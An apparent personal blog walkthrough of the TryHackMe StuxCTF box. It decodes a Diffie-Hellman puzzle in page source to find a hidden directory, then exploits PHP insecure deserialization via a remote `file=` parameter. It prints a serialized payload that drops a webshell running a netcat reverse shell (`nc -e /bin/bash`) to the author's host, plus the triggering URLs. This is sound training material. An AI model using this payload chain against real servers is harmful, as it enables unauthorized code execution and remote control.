---
title: "TryHackMe StuxCTF Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-08-18 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,StuxCTF,Walkthrough,Linux]
image :
    path : /assets/img/stuxctf/banner.png
---

- StuxCTF is a Linux box on TryHackMe with a real CTF flavour . we solve a Diffie-Hellman exchange hidden in the page source to find a secret directory , then abuse a PHP insecure deserialization bug in that directory to get code execution and read the flags .

| Name       | StuxCTF   |
| ---------- | --------- |
| Level      | Hard      |
| Technology | Linux     |
| Platform   | Tryhackme |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- nmap shows SSH and an Apache web server , and the robots.txt points at a `/StuxCTF/` directory .

```bash
nmap -sC -sV 10.10.43.209
```

```
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
| http-robots.txt: 1 disallowed entry
|_/StuxCTF/
```

- looking at the source of that page , there is a very interesting commented block : a set of Diffie-Hellman values ( a big prime `p` , a generator `g` , secrets `a` and `b` , and `g^c` ) .

```
p: 9975298661930085086019708402870402191114171745913160469454315876556947370642799226714405016920875594030192024506376929926694545081888689821796050434591251;
g: 7;
a: 330;
b: 450;
g^c: 6091917800833598741530924081762225477418277010142022622731688158297759621329407070985497917078988781448889947074350694220209769840915705739528359582454617;
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- the idea with Diffie-Hellman is that the shared secret is `g^(a·b·c) mod p` . we already have `g^c` , so raising that to the power `a` and then `b` ( all mod `p` ) gives us the shared key . i just did the math in python .

```python
p = 9975298661930085086019708402870402191114171745913160469454315876556947370642799226714405016920875594030192024506376929926694545081888689821796050434591251
a = 330
b = 450
gc = 6091917800833598741530924081762225477418277010142022622731688158297759621329407070985497917078988781448889947074350694220209769840915705739528359582454617
gac = (gc ** a) % p
gabc = (gac ** b) % p
print(str(gabc)[:128])
```

- taking the first 128 digits of that result gave me a directory name , and browsing to it loaded a page with a `?file=` parameter .

```
http://10.10.97.137/4731502893726489553913132817668435073257703998402300518920399388568732895380420270497705080780083292819852656706944604442285505527079932762337253841976839/
```

- requesting the page's own `index.php` source ( it comes back hex encoded and reversed ) revealed exactly what is happening behind the scenes .

```php
class file {
    public $file = "dump.txt";
    public $data = "dump test";
    function __destruct(){
        file_put_contents($this->file, $this->data);
    }
}
$file_name = $_GET['file'];
...
unserialize(file_get_contents($file_name));
```

- that last line is the vulnerability . the page calls `unserialize()` on the contents of whatever file we point `file=` at . if i feed it a serialized `file` object , its `__destruct()` will run and write `$data` into `$file` , which is an arbitrary file write .

![](/assets/img/stuxctf/20240908160639.png)

## <span style="color: DarkSalmon;"><b># Exploitation</b></span>
---------
- so i crafted a serialized `file` object that writes a PHP webshell to the web root , hosted that serialized payload on my machine , and pointed the vulnerable `file=` parameter at it .

```php
<?php
class file
{
 public $file = 'remote.php';
 public $data = '<?php shell_exec("nc -e /bin/bash <my-ip> 4444"); ?>';
}
echo (serialize(new file));
?>
```

```bash
php remote.php > remote.txt
```

- pointing the page at my remote serialized payload triggered the deserialization and dropped `remote.php` on the server , and then just visiting that shell fired my netcat listener .

```
http://10.10.153.10/<secret-dir>/?file=http://<my-ip>/remote.txt
http://10.10.153.10/<secret-dir>/remote.php
```

![](/assets/img/stuxctf/20240908164459.png)

- that landed me a shell , and from there i could read the user flag in grecia's home directory , and then finish off the box for the root flag .

```bash
$ cat /home/grecia/user.txt
```

- StuxCTF is a brilliant little room , it forces you to actually understand the Diffie-Hellman exchange to even find the entry point , and then rewards you with a clean PHP object injection to finish .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
